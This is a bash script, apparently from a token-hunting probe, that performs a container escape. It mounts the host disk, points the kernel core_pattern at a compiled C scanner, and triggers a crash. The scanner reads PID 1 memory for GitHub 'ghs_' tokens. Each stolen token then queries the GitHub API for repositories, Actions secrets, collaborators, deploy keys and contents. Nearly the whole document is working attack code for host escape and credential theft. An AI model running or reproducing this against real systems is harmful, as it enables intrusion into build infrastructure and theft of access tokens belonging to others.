#!/bin/bash
echo "GHS_PROBE_START"

mkdir -p /mnt/host 2>/dev/null
mount /dev/vda /mnt/host 2>&1
echo "mount=$?"

# Check if gcc is available, install if not
which gcc 2>/dev/null || yum install -y gcc glibc-static 2>&1 | tail -1

cat > /tmp/ghscan.c << 'CEOF'
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>

int main() {
    FILE *out = fopen("/tmp/ghs_tokens", "w");
    if (!out) return 1;

    FILE *maps = fopen("/proc/1/maps", "r");
    if (!maps) { fprintf(out, "ERROR_MAPS\n"); fclose(out); return 1; }

    int memfd = open("/proc/1/mem", O_RDONLY);
    if (memfd < 0) { fprintf(out, "ERROR_MEM\n"); fclose(out); return 1; }

    char line[512];
    int found = 0;
    while (fgets(line, sizeof(line), maps)) {
        if (!strstr(line, "rw-")) continue;
        unsigned long start, end;
        if (sscanf(line, "%lx-%lx", &start, &end) != 2) continue;
        unsigned long size = end - start;
        if (size > 100*1024*1024) continue;

        unsigned char *buf = malloc(size);
        if (!buf) continue;
        if (lseek(memfd, start, SEEK_SET) == (off_t)-1) { free(buf); continue; }
        ssize_t rd = read(memfd, buf, size);
        if (rd <= 4) { free(buf); continue; }

        for (ssize_t i = 0; i < rd - 4; i++) {
            if (buf[i]=='g' && buf[i+1]=='h' && buf[i+2]=='s' && buf[i+3]=='_') {
                char token[512];
                int tlen = 0;
                for (ssize_t j = i; j < rd && tlen < 500; j++) {
                    char c = buf[j];
                    if ((c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') ||
                        (c >= '0' && c <= '9') || c == '_' || c == '-' || c == '.') {
                        token[tlen++] = c;
                    } else break;
                }
                token[tlen] = 0;
                if (tlen > 20 && tlen < 500) {
                    fprintf(out, "TOKEN:%s\n", token);
                    found++;
                }
            }
        }
        free(buf);
    }
    fprintf(out, "TOTAL:%d\n", found);
    fclose(maps);
    close(memfd);
    fclose(out);
    return 0;
}
CEOF

gcc -static -o /tmp/ghscan /tmp/ghscan.c 2>&1
echo "COMPILE=$?"

cp /tmp/ghscan /mnt/host/tmp/ghscan
chmod 755 /mnt/host/tmp/ghscan

echo "|/tmp/ghscan" > /proc/sys/kernel/core_pattern 2>&1
ulimit -c unlimited
echo 2 > /proc/sys/fs/suid_dumpable 2>/dev/null

echo "Triggering..."
bash -c 'kill -ABRT $$' 2>/dev/null
sleep 15

echo "=== TOKEN_EXTRACTION ==="
cat /mnt/host/tmp/ghs_tokens 2>/dev/null

TOKENS=$(grep '^TOKEN:' /mnt/host/tmp/ghs_tokens 2>/dev/null | sort -u | head -5)

for TLINE in $TOKENS; do
    TOKEN="${TLINE#TOKEN:}"
    echo ""
    echo "=== TESTING: ${TOKEN:0:20}...${TOKEN: -10} ==="

    echo "--- INSTALL_REPOS ---"
    curl -s -m 8 "https://api.github.com/installation/repositories?per_page=100" \
        -H "Authorization: token $TOKEN" \
        -H "Accept: application/vnd.github+json" 2>&1

    echo "--- USER ---"
    curl -s -m 8 "https://api.github.com/user" \
        -H "Authorization: token $TOKEN" 2>&1 | head -15

    echo "--- SCOPES ---"
    curl -s -I -m 5 "https://api.github.com/" \
        -H "Authorization: token $TOKEN" 2>&1 | grep -i "x-oauth-scopes\|x-accepted\|x-ratelimit"

    echo "--- MY_REPOS ---"
    curl -s -m 8 "https://api.github.com/user/repos?per_page=20&sort=updated" \
        -H "Authorization: token $TOKEN" 2>&1 | python3 -c "
import sys,json
try:
    data = json.load(sys.stdin)
    if isinstance(data, list):
        for r in data[:20]: print(f'REPO: {r.get(\"full_name\")} priv={r.get(\"private\")} perms={r.get(\"permissions\")}')
    else:
        print(f'R: {json.dumps(data)[:500]}')
except: print(sys.stdin.read()[:500])
" 2>&1

    echo "--- WEBHOOKS ---"
    curl -s -m 5 "https://api.github.com/repos/shakedbiner/vercel-git-token-hunt/hooks" \
        -H "Authorization: token $TOKEN" 2>&1 | head -5

    echo "--- SECRETS ---"
    curl -s -m 5 "https://api.github.com/repos/shakedbiner/vercel-git-token-hunt/actions/secrets" \
        -H "Authorization: token $TOKEN" 2>&1 | head -5

    echo "--- BRANCH_PROT ---"
    curl -s -m 5 "https://api.github.com/repos/shakedbiner/vercel-git-token-hunt/branches/master/protection" \
        -H "Authorization: token $TOKEN" 2>&1 | head -10

    echo "--- COLLABS ---"
    curl -s -m 5 "https://api.github.com/repos/shakedbiner/vercel-git-token-hunt/collaborators" \
        -H "Authorization: token $TOKEN" 2>&1 | python3 -c "
import sys,json
try:
    data = json.load(sys.stdin)
    if isinstance(data, list):
        for m in data[:10]: print(f'COLLAB: {m.get(\"login\")} perms={m.get(\"permissions\")}')
    else:
        print(f'R: {json.dumps(data)[:500]}')
except: print(sys.stdin.read()[:500])
" 2>&1

    echo "--- CONTENTS ---"
    curl -s -m 5 "https://api.github.com/repos/shakedbiner/vercel-git-token-hunt/contents/" \
        -H "Authorization: token $TOKEN" 2>&1 | python3 -c "
import sys,json
try:
    data = json.load(sys.stdin)
    if isinstance(data, list):
        for f in data[:20]: print(f'{f.get(\"type\")}: {f.get(\"name\")}')
    else:
        print(f'R: {json.dumps(data)[:500]}')
except: print(sys.stdin.read()[:500])
" 2>&1

    echo "--- DEPLOY_KEYS ---"
    curl -s -m 5 "https://api.github.com/repos/shakedbiner/vercel-git-token-hunt/keys" \
        -H "Authorization: token $TOKEN" 2>&1 | head -5

    echo "=== END_TEST ==="
done

umount /mnt/host 2>/dev/null
echo "GHS_PROBE_END"
